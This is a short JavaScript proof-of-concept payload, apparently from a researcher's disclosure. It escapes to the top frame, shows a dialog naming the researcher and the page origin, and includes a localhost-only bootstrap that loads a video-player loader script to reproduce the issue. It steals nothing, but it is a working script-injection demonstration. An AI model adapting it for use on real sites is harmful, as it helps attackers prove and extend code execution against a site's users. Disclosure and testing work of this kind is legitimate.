
!function () {
  let page;
  try {
    page = top;
    void page.document.body;
  } catch (_) {
    page = window;
  }
  const doc = page.document;

  function showProof() {
    if (!doc.body) return;
    if (doc.getElementById('m3ez')) return;

    const dialog = doc.createElement('dialog');
    dialog.id = 'm3ez';
    dialog.textContent = 'PoC by Supakiad S. (m3ez) — ' + page.location.origin;
    doc.body.append(dialog);

    if (typeof dialog.showModal === 'function') dialog.showModal();
    else dialog.setAttribute('open', '');
  }

  showProof();
  page.setTimeout(showProof, 2000);

  if (window.location.protocol === 'http:' &&
      window.location.hostname === '127.0.0.1' &&
      new URLSearchParams(window.location.search).has('loader') &&
      !document.querySelector('script[src*="/commonResources/playerLoader/Player.Loader."]')) {
    if (!window.location.href.includes('Player.Loader.')) {
      const beforeHash = window.location.href.split('#', 1)[0];
      const separator = window.location.search ? '&' : '?';
      window.history.replaceState(window.history.state, '',
        beforeHash + separator + 'm3ezBootstrap=Player.Loader.' + window.location.hash);
    }
    const player = document.createElement('script');
    player.src = '/commonResources/playerLoader/Player.Loader.521a6e1adc0169d7.js';
    document.head.append(player);
  }
}();
